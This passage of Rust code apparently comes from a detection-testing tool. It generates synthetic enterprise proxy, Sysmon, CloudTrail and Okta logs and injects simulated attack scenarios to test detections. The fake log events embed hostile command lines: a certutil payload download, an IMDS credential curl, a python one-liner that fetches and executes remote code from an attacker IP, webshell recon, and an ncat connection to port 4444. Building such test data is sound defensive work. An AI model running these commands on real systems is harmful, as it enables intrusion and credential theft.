            "LDAP/DC-01.corp.local",
            "HOST/SRV-APP01.corp.local",
        ];
        // Ensure `ws-fin-010.corp.local` (`10.1.5.10`) builds a clean baseline of only 2 normal AES256 SPNs
        let (user_short, ws_name, client_ip, spn) = if rng.random_bool(0.08) {
            let spn = if rng.random_bool(0.5) {
                "HTTP/intranet.corp.local"
            } else {
                "cifs/SRV-FILE01.corp.local"
            };
            ("mgarcia", "WS-FIN-010", "10.1.5.10", spn)
        } else {
            let h = stable_hash(&entity.hostname);
            let spn = NORMAL_SPNS[(h % 2) + rng.random_range(0..2)];
            let short = entity.user.split('\\').next_back().unwrap_or(&entity.user);
            (short, entity.hostname.as_str(), entity.ip.as_str(), spn)
        };
        return winevt.generate_kerberos_tgs_4769(
            eff_ts,
            "DC-01.corp.local",
            user_short,
            "CORP.LOCAL",
            spn,
            "0x12",
            client_ip,
            ws_name,
            rng,
        );
    }
    winevt.generate(eff_ts, entity, all_entities, rng)
}

/// Realistic workstation-vs-server outbound corporate proxy (`conduit_proxy`, OCSF 4002)
/// generator for 2.7.3 Continuous Baselines:
/// - **Servers (`SRV-*`, `10.2.x.x`)**: tight, role-scoped habitual egress set (5–10 vendor APIs,
///   package repos, telemetry, OS updates) with stable CDN/upstream IPs so any weird external domain
///   called from a server immediately stands out.
/// - **Workstations (`WS-*`/`LT-*`, `10.1.x.x`)**: messy real-world enterprise browsing soup
///   (SaaS tenant shards, ad-tech pixels, random `*.cloudfront.net` / `*.sendgrid.net` /
///   `*.s3-accelerate.amazonaws.com` / `*.doubleclick.net`, SafeBrowsing/OCSP, and long-tail vendor
///   domains) testing baseline resilience against noisy daily browser traffic.
pub fn generate_realistic_proxy(
    ts: DateTime<Utc>,
    entity: &Entity,
    cfg: RealisticBaselineConfig,
    rng: &mut impl Rng,
) -> Event {
    let eff_ts = if rng.random::<f64>() < cfg.oom_stress_rate * 0.05 {
        ts - Duration::hours(48)
    } else {
        ts
    };
    let h = stable_hash(&entity.hostname);
    let server = is_server_entity(entity);

    const SERVER_WEB_DOMAINS: &[(&str, &str, &str, &str)] = &[
        ("api.stripe.com", "54.187.205.235", "/v1/charges", "business"),
        ("s3.us-east-1.amazonaws.com", "52.217.136.40", "/acme-assets/logo.png", "cloud_infrastructure"),
        ("http-intake.logs.datadoghq.com", "34.120.50.10", "/api/v2/logs", "telemetry"),
        ("login.microsoftonline.com", "20.190.159.4", "/oauth2/v2.0/token", "identity"),
        ("registry.npmjs.org", "104.16.24.34", "/@acme/sdk", "software_updates"),
        ("sentry.io", "34.120.195.249", "/api/42/envelope/", "telemetry"),
    ];
    const SERVER_INFRA_DOMAINS: &[(&str, &str, &str, &str)] = &[
        ("download.windowsupdate.com", "13.107.4.50", "/msdownload/update/v3/static/trustedr/en/authrootstl.cab", "software_updates"),
        ("ctldl.windowsupdate.com", "13.107.4.52", "/msdownload/update/v3/static/trustedr/en/disallowedcertstl.cab", "software_updates"),
        ("ocsp.digicert.com", "93.184.220.29", "/MFEwTzBNMEswSTAJBgUrDgMCGgUABBT", "infrastructure"),
        ("crl.microsoft.com", "20.190.160.12", "/pki/crl/products/MicRooCerAut.crl", "infrastructure"),
        ("http-intake.logs.datadoghq.com", "34.120.50.10", "/api/v2/logs", "telemetry"),
        ("deb.debian.org", "151.101.2.132", "/debian/dists/bookworm/InRelease", "software_updates"),
    ];
    const SERVER_CI_DOMAINS: &[(&str, &str, &str, &str)] = &[
        ("api.github.com", "140.82.114.6", "/repos/acme/platform/releases", "developer"),
        ("registry-1.docker.io", "34.205.13.154", "/v2/library/debian/manifests/bookworm", "developer"),
        ("pypi.org", "151.101.0.223", "/simple/requests/", "developer"),
        ("index.crates.io", "13.226.210.42", "/config.json", "developer"),
        ("s3.us-east-1.amazonaws.com", "52.217.136.40", "/acme-builds/cache.tar.zst", "cloud_infrastructure"),
        ("http-intake.logs.datadoghq.com", "34.120.50.10", "/api/v2/logs", "telemetry"),
    ];
    const WORKSTATION_LONG_TAIL: &[(&str, &str, &str, &str)] = &[
        ("acme-prod.my.salesforce.com", "13.110.54.8", "/services/data/v61.0/query", "saas"),
        ("acme-my.sharepoint.com", "13.107.136.9", "/personal/docs/Q4.xlsx", "saas"),
        ("files.slack.com", "34.230.144.20", "/files-pri/T01/screenshot.png", "collaboration"),
        ("teams.microsoft.com", "52.114.128.44", "/api/mt/part/amer-01/beta/users", "collaboration"),
        ("github.com", "140.82.112.4", "/acme/nanosiem/pulls", "developer"),
        ("docs.google.com", "142.250.190.46", "/document/d/1x9k2m/edit", "saas"),
        ("pixel-us-east.doubleclick.net", "142.250.190.10", "/pagead/viewthroughconversion/", "advertising"),
        ("safebrowsing.googleapis.com", "142.250.190.74", "/v4/threatListUpdates:fetch", "security"),
        ("ocsp.pki.goog", "142.250.190.35", "/gts1c3", "infrastructure"),
        ("cdn.segment.io", "13.226.210.90", "/analytics.js/v1/acme/analytics.min.js", "analytics"),
        ("js.intercomcdn.com", "34.201.44.11", "/shim.latest.js", "saas"),
        ("events.launchdarkly.com", "35.168.12.90", "/bulk", "analytics"),
        ("assets.calendly.com", "104.18.14.92", "/assets/external/widget.js", "saas"),
        ("uploads.linear.app", "104.18.22.14", "/img/issue-preview.webp", "saas"),
        ("media.licdn.com", "151.101.1.12", "/dms/image/C4E03AQ/profile.jpg", "social"),
        ("static.zdassets.com", "104.16.53.111", "/ekr/snippet.js", "saas"),
        ("telemetry-v2.browser-intake-datadoghq.com", "34.120.50.14", "/api/v2/rum", "telemetry"),
        ("update.googleapis.com", "142.250.190.99", "/service/update2/json", "software_updates"),
        ("settings-win.data.microsoft.com", "20.190.161.18", "/settings/v3.0/windows/telemetry", "telemetry"),
        ("pbs.twimg.com", "151.101.44.157", "/media/preview.jpg", "social"),
    ];

    let (host, upstream_ip, path, category): (String, &str, &str, &str) = if server {
        let pool = if entity.hostname.contains("WEB") || entity.hostname.contains("APP") {
            SERVER_WEB_DOMAINS
        } else if entity.hostname.contains("CI") || entity.hostname.contains("MON") || entity.hostname.contains("LOG") {
            SERVER_CI_DOMAINS
        } else {
            SERVER_INFRA_DOMAINS
        };
        let (d, ip, p, cat) = pool[rng.random_range(0..pool.len())];
        (d.to_string(), ip, p, cat)
    } else {
        // Workstations: messy real-world browsing soup + dynamic CDN/ad/pixel subdomains!
        let r: f64 = rng.random();
        if r < 0.25 {
            match rng.random_range(0u8..5) {
                0 => (format!("d{:08x}.cloudfront.net", rng.random::<u32>()), "13.226.210.18", "/static/bundle.js", "cdn"),
                1 => (format!("trk-{}.sendgrid.net", rng.random_range(1000u32..9999)), "167.89.115.42", "/wf/open", "advertising"),
                2 => (format!("b{:06x}.s3-accelerate.amazonaws.com", rng.random::<u32>() & 0xffffff), "52.217.136.44", "/uploads/att.png", "cdn"),
                3 => (format!("edge-{:06x}.akamaized.net", rng.random::<u32>() & 0xffffff), "23.215.104.22", "/media/thumb.webp", "cdn"),
                _ => (format!("beacon-{}.nr-data.net", rng.random_range(100u32..999)), "162.247.243.146", "/1/beacon", "analytics"),
            }
        } else if r < 0.25 + cfg.oom_stress_rate * 0.25 {
            // Long-tail random vendor/marketing domains workstations hit from email links/web searches
            let idx = rng.random_range(100u32..999);
            (format!("blog-{idx}.vendor-news-portal.com"), "104.21.44.19", "/articles/release-notes", "news")
        } else {
            // Deterministic per-workstation favorite slice + general browsing pool
            let pick = if rng.random_bool(0.75) {
                (h + rng.random_range(0..8)) % WORKSTATION_LONG_TAIL.len()
            } else {
                rng.random_range(0..WORKSTATION_LONG_TAIL.len())
            };
            let (d, ip, p, cat) = WORKSTATION_LONG_TAIL[pick];
            (d.to_string(), ip, p, cat)
        }
    };

    let (username, auth_method) = if server || rng.random_bool(0.45) {
        (serde_json::Value::Null, serde_json::Value::Null)
    } else {
        let u = entity.user.split('\\').next_back().unwrap_or(&entity.user).to_ascii_lowercase();
        (serde_json::json!(format!("{u}@corp.example")), serde_json::json!("kerberos"))
    };

    let log_entry = serde_json::json!({
        "id": crate::rng::uuid().to_string(),
        "timestamp": eff_ts.format("%Y-%m-%dT%H:%M:%S%.9fZ").to_string(),
        "client_ip": entity.ip,
        "username": username,
        "auth_method": auth_method,
        "method": if path.contains("/api/") || path.contains("/bulk") { "POST" } else { "GET" },
        "scheme": "https",
        "host": host,
        "port": 443,
        "path": path,
        "full_url": format!("https://{host}{path}"),
        "category": category,
        "action": "allow",
        "rule_id": serde_json::Value::Null,
        "status_code": 200,
        "request_bytes": rng.random_range(180u64..1800),
        "response_bytes": rng.random_range(640u64..64000),
        "duration_ms": rng.random_range(12u64..280),
        "tls_intercepted": true,
        "upstream_addr": format!("{upstream_ip}:443"),
        "cache_status": "MISS",
        "content_type": if path.ends_with(".js") { "application/javascript" } else { "application/json" },
        "threat_score": 0.04,
        "threat_tier": "tier0",
        "threat_blocked": false,
        "threat_signals": [{"name": "dga_entropy", "score": 0.04, "tier": "tier0"}],
    });

    Event {
        message: serde_json::to_string(&log_entry).unwrap(),
        timestamp: eff_ts.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
        source_type: "conduit_proxy".to_string(),
        display_label: format!("[proxy:real] {} -> {}", entity.hostname, host),
    }
}

/// Generate one of 13 real-world correlated attack needles for `--inject-attacks` during
/// a 15-day enterprise baseline soak so operators can verify both bounded RAM AND live
/// detection recall across cloud, SaaS, K8s, AD, GitHub CI, DNS, and endpoint chains.
pub fn generate_attack_needle(
    scenario_idx: u64,
    ts: DateTime<Utc>,
    entity: &Entity,
    cf: &CloudflareGenerator,
    okta: &OktaGenerator,
    linux_sysmon: &LinuxSysmonGenerator,
    rng: &mut impl Rng,
) -> (&'static str, Vec<Event>) {
    match (scenario_idx as usize) % ATTACK_SCENARIO_COUNT {
        // 0: Hard-Mode Web-to-EDR IIS Webshell (3 phase-locked Cloudflare POSTs + w3wp -> cmd recon!)
        0 => {
            let mut evs = Vec::new();
            let cmds = [
                r"C:\Windows\System32\cmd.exe /c whoami",
                r"C:\Windows\System32\cmd.exe /c nltest /dclist:",
                r"C:\Windows\System32\cmd.exe /c certutil -urlcache -f http://198.51.100.77/p.exe C:\tmp\p.exe",
            ];
            for (i, cmd) in cmds.iter().enumerate() {
                let t_web = ts + Duration::milliseconds((i as i64) * 2_500);
                let t_edr = t_web + Duration::milliseconds(115);
                evs.push(cf.generate_scripted_http(
                    t_web,
                    "billing.corp.example",
                    "POST",
                    "/uploads/shell.aspx",
                    "198.51.100.77",
                    64500,
                    &entity.ip,
                    200,
                    240,
                    9,
                    &format!("atk-ws-{scenario_idx}-{i}"),
                ));
                let msg = serde_json::json!({
                    "channel": "Microsoft-Windows-Sysmon/Operational",
                    "computer": entity.fqdn(),
                    "event_id": 1,
                    "host": entity.fqdn(),
                    "provider_name": "Microsoft-Windows-Sysmon",
                    "timestamp": t_edr.format("%Y-%m-%dT%H:%M:%S%.6fZ").to_string(),
                    "event_data": {
                        "UtcTime": t_edr.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
                        "ProcessGuid": format!("{{{}}}", crate::rng::uuid()),
                        "ProcessId": (51000 + i).to_string(),
                        "Image": r"C:\Windows\System32\cmd.exe",
                        "CommandLine": cmd,
                        "User": r"IIS APPPOOL\BillingApp",
                        "ParentProcessId": "400",
                        "ParentImage": r"C:\Windows\System32\inetsrv\w3wp.exe",
                        "ParentCommandLine": r"C:\Windows\System32\inetsrv\w3wp.exe -ap BillingApp",
                    }
                });
                evs.push(Event {
                    message: serde_json::to_string(&msg).unwrap(),
                    timestamp: t_edr.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
                    source_type: "windows_sysmon".to_string(),
                    display_label: format!("[atk:webshell] {}", entity.hostname),
                });
            }
            ("web_edr_iis_webshell", evs)
        }
        // 1: Hard-Mode Blind POST SSRF -> OAST DNS Callback
        1 => {
            let mut evs = Vec::new();
            for i in 0..3i64 {
                let t_web = ts + Duration::milliseconds(i * 2_000);
                let t_dns = t_web + Duration::milliseconds(130);
                evs.push(cf.generate_scripted_http(
                    t_web,
                    "portal.corp.example",
                    "POST",
                    "/api/v2/preview",
                    "185.220.101.44",
                    205100,
                    &entity.ip,
                    200,
                    410,
                    6,
                    &format!("atk-ssrf-{scenario_idx}-{i}"),
                ));
                let msg = serde_json::json!({
                    "channel": "Microsoft-Windows-Sysmon/Operational",
                    "computer": entity.fqdn(),
                    "event_id": 22,
                    "host": entity.fqdn(),
                    "provider_name": "Microsoft-Windows-Sysmon",
                    "timestamp": t_dns.format("%Y-%m-%dT%H:%M:%S%.6fZ").to_string(),
                    "event_data": {
                        "UtcTime": t_dns.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
                        "ProcessId": "52001",
                        "Image": r"C:\Program Files\Java\bin\java.exe",
                        "QueryName": format!("probe{scenario_idx}{i}x9k2m8.oastify.com"),
                        "QueryStatus": "0",
                        "User": r"NT AUTHORITY\NETWORK SERVICE",
                    }
                });
                evs.push(Event {
                    message: serde_json::to_string(&msg).unwrap(),
                    timestamp: t_dns.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
                    source_type: "windows_sysmon".to_string(),
                    display_label: format!("[atk:ssrf_oast] {}", entity.hostname),
                });
            }
            ("blind_post_ssrf_oast", evs)
        }
        // 2: CloudTrail IAM Compromise + AccessDenied Enumeration Storm
        2 => {
            let mut evs = Vec::new();
            let denied_ops = [
                ("iam.amazonaws.com", "ListUsers"),
                ("iam.amazonaws.com", "GetAccountAuthorizationDetails"),
                ("secretsmanager.amazonaws.com", "ListSecrets"),
                ("secretsmanager.amazonaws.com", "GetSecretValue"),
                ("kms.amazonaws.com", "ListKeys"),
                ("s3.amazonaws.com", "GetBucketPolicy"),
                ("sts.amazonaws.com", "GetFederationToken"),
                ("organizations.amazonaws.com", "DescribeOrganization"),
            ];
            let uname = entity.user.split('\\').next_back().unwrap_or("alice").to_ascii_lowercase();
            let arn = format!("arn:aws:sts::811596193553:assumed-role/AWSReservedSSO_ReadOnly/{uname}@corp.example");
            for (i, (svc, op)) in denied_ops.iter().enumerate() {
                let t = ts + Duration::seconds(i as i64 * 2);
                let p = serde_json::json!({
                    "eventVersion": "1.08",
                    "userIdentity": { "type": "AssumedRole", "arn": arn, "accountId": "811596193553" },
                    "eventTime": t.format("%Y-%m-%dT%H:%M:%SZ").to_string(),
                    "eventSource": svc,
                    "eventName": op,
                    "awsRegion": "ap-southeast-1",
                    "sourceIPAddress": "185.220.101.77",
                    "errorCode": "AccessDenied",
                    "errorMessage": "User is not authorized",
                    "eventID": format!("{}", crate::rng::uuid()),
                    "recipientAccountId": "811596193553",
                });
                evs.push(Event {
                    message: serde_json::to_string(&p).unwrap(),
                    timestamp: t.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
                    source_type: "aws_cloudtrail".to_string(),
                    display_label: format!("[atk:cloud_denied] {op}"),
                });
            }
            // Followed by privileged CreateAccessKey!
            let t_priv = ts + Duration::seconds(20);
            let p = serde_json::json!({
                "eventVersion": "1.08",
                "userIdentity": { "type": "AssumedRole", "arn": arn, "accountId": "811596193553" },
                "eventTime": t_priv.format("%Y-%m-%dT%H:%M:%SZ").to_string(),
                "eventSource": "iam.amazonaws.com",
                "eventName": "CreateAccessKey",
                "awsRegion": "ap-southeast-1",
                "sourceIPAddress": "185.220.101.77",
                "eventID": format!("{}", crate::rng::uuid()),
                "recipientAccountId": "811596193553",
            });
            evs.push(Event {
                message: serde_json::to_string(&p).unwrap(),
                timestamp: t_priv.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
                source_type: "aws_cloudtrail".to_string(),
                display_label: "[atk:cloud_priv] CreateAccessKey".to_string(),
            });
            ("cloud_iam_recon_and_priv", evs)
        }
        // 3: Okta MFA Fatigue + New-ASN/Country/MFA Takeover
        3 => {
            let uname = entity.user.split('\\').next_back().unwrap_or("alice").to_ascii_lowercase();
            let email = format!("{uname}@corp.example");
            let mut evs = Vec::new();
            for i in 0..8i64 {
                evs.push(okta.generate_scripted_auth(
                    ts + Duration::seconds(i * 3),
                    &email,
                    "user.authentication.auth_via_mfa",
                    "FAILURE",
                    "185.220.101.88",
                    205100,
                    "RU",
                    "SMS",
                    "Microsoft Office 365",
                    rng,
                ));
            }
            evs.push(okta.generate_scripted_auth(
                ts + Duration::seconds(30),
                &email,
                "user.session.start",
                "SUCCESS",
                "185.220.101.88",
                205100,
                "RU",
                "SMS",
                "AWS IAM Identity Center",
                rng,
            ));
            ("okta_mfa_fatigue_takeover", evs)
        }
        // 4: Linux Netcat Internal Lateral C2 (`10.0.76.44:4444`, `DestinationHostname="-"`) + Java shell-less RCE
        4 => {
            // Align with Role 0 (`h % 4 == 0`) in `LinuxSysmonGenerator` so the attack lands
            // on an actually matured `web-lnx-XXX.corp.local` web server!
            let h = stable_hash(&entity.hostname);
            let host = format!("web-lnx-{:03}.corp.local", ((h & !3) % 64) + 1);
            let evs = vec![
                linux_sysmon.build_eid1_xml(
                    ts,
                    &host,
                    55101,
                    500,
                    "tomcat",
                    "/usr/lib/jvm/java-21/bin/java",
                    "/usr/bin/whoami",
                    "/usr/bin/whoami",
                    rng,
                ),
                linux_sysmon.build_eid1_xml(
                    ts + Duration::milliseconds(600),
                    &host,
                    55102,
                    500,
                    "tomcat",
                    "/usr/lib/jvm/java-21/bin/java",
                    "/usr/bin/id",
                    "/usr/bin/id",
                    rng,
                ),
                linux_sysmon.build_eid3_xml(
                    ts + Duration::milliseconds(1200),
                    &host,
                    55103,
                    "/usr/bin/ncat",
                    "tomcat",
                    &entity.ip,
                    "10.0.76.44",
                    "-",
                    4444,
                    rng,
                ),
            ];
            ("linux_java_rce_and_internal_ncat", evs)
        }
        // 5: Server-Estate Weird Domain Egress via Conduit Proxy + DNS (pops cleanly amid noisy workstation browsing!)
        5 => {
            let mut evs = Vec::new();
            for (i, (weird_host, path)) in [
                ("cdn-telemetry-sync-8a4f.xyz", "/v2/beacon/stage"),
                ("exfil-stage-92a1.top", "/upload/dump.bin"),
            ]
            .iter()
            .enumerate()
            {
                let t = ts + Duration::seconds(i as i64 * 3);
                let proxy_entry = serde_json::json!({
                    "id": crate::rng::uuid().to_string(),
                    "timestamp": t.format("%Y-%m-%dT%H:%M:%S%.9fZ").to_string(),
                    "client_ip": entity.ip,
                    "username": serde_json::Value::Null,
                    "auth_method": serde_json::Value::Null,
                    "method": "POST",
                    "scheme": "https",
                    "host": weird_host,
                    "port": 443,
                    "path": path,
                    "full_url": format!("https://{weird_host}{path}"),
                    "category": "uncategorized",
                    "action": "allow",
                    "rule_id": serde_json::Value::Null,
                    "status_code": 200,
                    "request_bytes": 18432,
                    "response_bytes": 512,
                    "duration_ms": 145,
                    "tls_intercepted": false,
                    "upstream_addr": "185.220.101.91:443",
                    "cache_status": "MISS",
                    "content_type": "application/octet-stream",
                    "threat_score": 0.78,
                    "threat_tier": "tier2",
                    "threat_blocked": false,
                    "threat_signals": [{"name": "newly_registered", "score": 0.78, "tier": "tier2"}],
                });
                evs.push(Event {
                    message: serde_json::to_string(&proxy_entry).unwrap(),
                    timestamp: t.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
                    source_type: "conduit_proxy".to_string(),
                    display_label: format!("[atk:srv_weird_domain] {} -> {weird_host}", entity.hostname),
                });
            }
            let t_dns = ts + Duration::seconds(1);
            let dns_msg = serde_json::json!({
                "channel": "Microsoft-Windows-Sysmon/Operational",
                "computer": entity.fqdn(),
                "event_id": 22,
                "host": entity.fqdn(),
                "provider_name": "Microsoft-Windows-Sysmon",
                "timestamp": t_dns.format("%Y-%m-%dT%H:%M:%S%.6fZ").to_string(),
                "event_data": {
                    "UtcTime": t_dns.format("%Y-%m-%d %H:%M:%S.%3f").to_string(),
                    "ProcessId": "53100",
                    "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                    "QueryName": format!("stg{scenario_idx}k9m2.cdn-telemetry-sync-8a4f.xyz"),
                    "QueryStatus": "0",
                    "User": r"NT AUTHORITY\SYSTEM",
                }
            });
            evs.push(Event {
                message: serde_json::to_string(&dns_msg).unwrap(),
                timestamp: t_dns.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
                source_type: "windows_sysmon".to_string(),
                display_label: format!("[atk:srv_weird_dns] {}", entity.hostname),
            });
            // Also emit external weird-port `:4352` C2 probes (both firewall-REJECT and allowed egress)
            // so `network.host_external_port` is validated end-to-end on both blocked and allowed C2 ports!
            let vpc = AwsVpcFlowGenerator::new();
            let inst_id = format!("i-0{:016x}", stable_hash(&entity.hostname));
            evs.push(vpc.generate_scripted_flow(
                ts + Duration::seconds(2),
                &entity.ip,
                "185.220.101.91",
                51432,
                4352,
                6,
                4,
                240,
                "REJECT",
                "egress",
                &inst_id,
                "us-east-1",
            ));
            evs.push(vpc.generate_scripted_flow(
                ts + Duration::seconds(3),
                &entity.ip,
                "185.220.101.91",
                51433,
                4352,
                6,
                18,
                8_192,
                "ACCEPT",
                "egress",
                &inst_id,
                "us-east-1",
            ));
            ("server_weird_domain_egress", evs)
        }
        // 6: Real-world AWS UAT Kafka unauth RCE -> IMDS credential theft -> CloudTrail -> EKS pivot
        6 => (
            "kafka_unauth_rce_imds_cloud_k8s",
            scenario_kafka_unauth_rce_imds_cloud_k8s(ts, linux_sysmon, rng),
        ),
        // 7: Web auth-bypass credential harvest -> direct local_password/direct_basic SaaS pivot
        7 => (
            "web_auth_bypass_cred_harvest_saas_pivot",
            scenario_web_auth_bypass_cred_harvest_saas_pivot(scenario_idx, ts, entity, cf, okta, rng),
        ),
        // 8: Automated AI pentest ZZ* DNS NXDOMAIN/TXT/NULL probes + rogue hostnames auth failures
        8 => (
            "ai_pentest_zz_dns_and_rogue_host",
            scenario_ai_pentest_zz_dns_and_rogue_host(ts, okta, rng),
        ),
        // 9: K8s service account token theft -> kube-system secrets list + cluster-admin CRB + hostPath DaemonSet
        9 => (
            "k8s_sa_token_theft_priv_escape",
            scenario_k8s_sa_token_theft_priv_escape(ts, rng),
        ),
        // 10: AD Kerberoasting (16 RC4 0x17 SPNs) -> SMB/WinRM lateral movement -> Domain Admins backdoor
        10 => (
            "ad_kerberoast_smb_lateral_domain_admin",
            scenario_ad_kerberoast_smb_lateral_domain_admin(ts, rng),
        ),
        // 11: GitHub CI supply chain & PAT compromise (PAT + SSH key + workflow tamper + 10 repo clones)
        11 => (
            "github_ci_supply_chain_and_pat",
            scenario_github_ci_supply_chain_and_pat(ts, entity, rng),
        ),
        // 12: Endpoint Office->mshta->PS + Run key persistence + ntds.dit/65 ransomware burst + dormant S3/M365 exfil
        12 => (
            "endpoint_persistence_ransomware_and_s3_exfil",
            scenario_endpoint_persistence_ransomware_and_s3_exfil(ts, entity, rng),
        ),
        // 13: Routine `apache2 -> curl` (0-bit process baseline) connecting via hidden URL / EID 3 socket to `ajsd833.tk`
        _ => (
            "common_apache_curl_hidden_url_to_tk",
            scenario_common_apache_curl_hidden_url_to_tk(ts, cf, linux_sysmon, rng),
        ),
    }
}

/// Scenario 6 (`kafka_unauth_rce_imds_cloud_k8s`):
/// 1. External attacker `198.51.100.77` connects to `kafka-uat-01:8083` & `:9092` (`aws_vpc_flow` / 4001)
/// 2. `java` spawns `/bin/sh -c "curl -s http://169.254.169.254/..."` + `python3` payload (`linux_sysmon` / 1007)
/// 3. IMDS `169.254.169.254:80` connection (`linux_sysmon` EID 3 + `aws_vpc_flow` / 4001)
/// 4. Stolen `kafka-uat-ec2-role` called from `198.51.100.77` in `aws_cloudtrail` (6003) + `AccessDenied` recon
/// 5. EKS pivot in `kubernetes_audit` (6003): `secrets/list` in `prod` + `pods/exec` into `prod/payments-api`
fn scenario_kafka_unauth_rce_imds_cloud_k8s(
    ts: DateTime<Utc>,
    linux_sysmon: &LinuxSysmonGenerator,
    rng: &mut impl Rng,
) -> Vec<Event> {
    let vpc = AwsVpcFlowGenerator::new();
    let k8s = KubernetesAuditGenerator::new();
    let attacker_ip = "198.51.100.77";

    // 1. Direct external unauthenticated ingress to Kafka Connect (:8083) & Broker (:9092)
    // 2. Java RCE spawning IMDS credential curl + python3 stager on `kafka-uat-01.corp.local`
    // 3. IMDS `169.254.169.254:80` connection (both Linux Sysmon EID 3 and VPC Flow)
    let mut evs = vec![
        vpc.generate_scripted_flow(
            ts,
            attacker_ip,
            KAFKA_UAT_IP,
            52411,
            8083,
            6,
            34,
            14_820,
            "ACCEPT",
            "ingress",
            KAFKA_UAT_INSTANCE_ID,
            "us-east-1",
        ),
        vpc.generate_scripted_flow(
            ts + Duration::seconds(2),
            attacker_ip,
            KAFKA_UAT_IP,
            52412,
            9092,
            6,
            28,
            9_440,
            "ACCEPT",
            "ingress",
            KAFKA_UAT_INSTANCE_ID,
            "us-east-1",
        ),
        linux_sysmon.build_eid1_xml(
            ts + Duration::seconds(4),
            KAFKA_UAT_HOST,
            56101,
            1420,
            "kafka",
            "/usr/lib/jvm/java-21/bin/java",
            "/bin/sh",
            "/bin/sh -c \"curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/kafka-uat-ec2-role\"",
            rng,
        ),
        linux_sysmon.build_eid1_xml(
            ts + Duration::seconds(6),
            KAFKA_UAT_HOST,
            56102,
            56101,
            "kafka",
            "/bin/sh",
            "/usr/bin/python3",
            "/usr/bin/python3 -c 'import urllib.request; exec(urllib.request.urlopen(\"http://198.51.100.77:8080/stage.py\").read())'",
            rng,
        ),
        linux_sysmon.build_eid3_xml(
            ts + Duration::seconds(5),
            KAFKA_UAT_HOST,
            56103,
            "/usr/bin/curl",
            "kafka",
            KAFKA_UAT_IP,
            "169.254.169.254",
            "-",
            80,
            rng,
        ),
        vpc.generate_scripted_flow(
            ts + Duration::seconds(5),
            KAFKA_UAT_IP,
            "169.254.169.254",
            47210,
            80,
            6,
            10,
            2_048,
            "ACCEPT",
            "egress",
            KAFKA_UAT_INSTANCE_ID,
            "us-east-1",
        ),
    ];

    // 4. Stolen `kafka-uat-ec2-role` abused from external attacker IP `198.51.100.77`
    let build_kafka_ct = |t: DateTime<Utc>,
                          svc: &str,
                          op: &str,
                          err_code: Option<&str>,
                          resources: Option<serde_json::Value>|
     -> Event {
        let mut payload = serde_json::json!({
            "eventVersion": "1.08",
            "userIdentity": {
                "type": "AssumedRole",
                "principalId": format!("AROA3Z2KAFKA000001:{KAFKA_UAT_INSTANCE_ID}"),
                "arn": KAFKA_UAT_ROLE_ARN,
                "accountId": "811596193553",
                "sessionContext": {
                    "sessionIssuer": {
                        "type": "Role",
                        "principalId": "AROA3Z2KAFKA000001",
                        "arn": "arn:aws:iam::811596193553:role/kafka-uat-ec2-role",
                        "accountId": "811596193553",
                        "userName": "kafka-uat-ec2-role",
                    },
                    "attributes": {
                        "creationDate": ts.format("%Y-%m-%dT%H:%M:%SZ").to_string(),
                        "mfaAuthenticated": "false",
                    }
                }
            },
            "eventTime": t.format("%Y-%m-%dT%H:%M:%SZ").to_string(),
            "eventSource": svc,
            "eventName": op,
            "awsRegion": "us-east-1",
            "sourceIPAddress": attacker_ip,
            "userAgent": "aws-cli/2.17.0 Python/3.12.4 Linux/6.8.0",
            "requestID": format!("{}", crate::rng::uuid()),
            "eventID": format!("{}", crate::rng::uuid()),
            "eventType": "AwsApiCall",
            "recipientAccountId": "811596193553",
        });
        if let Some(ec) = err_code {
            payload["errorCode"] = serde_json::json!(ec);
            payload["errorMessage"] =
                serde_json::json!(format!("User: {KAFKA_UAT_ROLE_ARN} is not authorized to perform: {op}"));
        }
        if let Some(res) = resources {
            payload["resources"] = res;
        }
        Event {
            message: serde_json::to_string(&payload).unwrap(),
            timestamp: t.format("%Y-%m-%dT%H:%M:%S%.3fZ").to_string(),
            source_type: "aws_cloudtrail".to_string(),
            display_label: format!("[atk:kafka_ct] {op}"),
        }
    };

    let stolen_calls: &[(&str, &str, Option<&str>, Option<serde_json::Value>)] = &[
        ("sts.amazonaws.com", "GetCallerIdentity", None, None),
        ("iam.amazonaws.com", "ListRoles", None, None),
        ("iam.amazonaws.com", "ListUsers", Some("AccessDenied"), None),
        (
            "iam.amazonaws.com",
            "GetAccountAuthorizationDetails",
            Some("AccessDenied"),
            None,
        ),
        (
            "organizations.amazonaws.com",
            "DescribeOrganization",
            Some("AccessDenied"),
            None,
        ),
        ("kms.amazonaws.com", "ListKeys", Some("AccessDenied"), None),
        (
            "s3.amazonaws.com",
            "GetBucketPolicy",
            Some("AccessDenied"),
            None,
        ),
        (
            "secretsmanager.amazonaws.com",
            "GetSecretValue",
            None,
            Some(serde_json::json!([{
                "type": "AWS::SecretsManager::Secret",
                "ARN": "arn:aws:secretsmanager:us-east-1:811596193553:secret:prod/eks/admin-kubeconfig"
            }])),
        ),
        (
            "eks.amazonaws.com",
            "DescribeCluster",
            None,
            Some(serde_json::json!([{
                "type": "AWS::EKS::Cluster",
                "ARN": "arn:aws:eks:us-east-1:811596193553:cluster/prod-eks"
            }])),
        ),
        (
            "sts.amazonaws.com",
            "AssumeRole",
            None,
            Some(serde_json::json!([{
                "type": "AWS::IAM::Role",
                "ARN": "arn:aws:iam::811596193553:role/eks-prod-admin"
            }])),
        ),
        (
            "ssm.amazonaws.com",
            "SendCommand",
            None,
            Some(serde_json::json!([{
                "type": "AWS::EC2::Instance",
                "ARN": format!("arn:aws:ec2:us-east-1:811596193553:instance/{KAFKA_UAT_INSTANCE_ID}")
            }])),
        ),
    ];
    for (i, (svc, op, err_code, res)) in stolen_calls.iter().enumerate() {
        evs.push(build_kafka_ct(
            ts + Duration::seconds(15 + (i as i64) * 2),
            svc,
            op,
            *err_code,
            res.clone(),
        ));
    }

    // 5. EKS pivot: `secrets/list` in `prod` + `pods/exec` into `prod/payments-api`
    evs.push(k8s.generate_scripted(
        ts + Duration::seconds(45),
        KAFKA_UAT_ROLE_ARN,
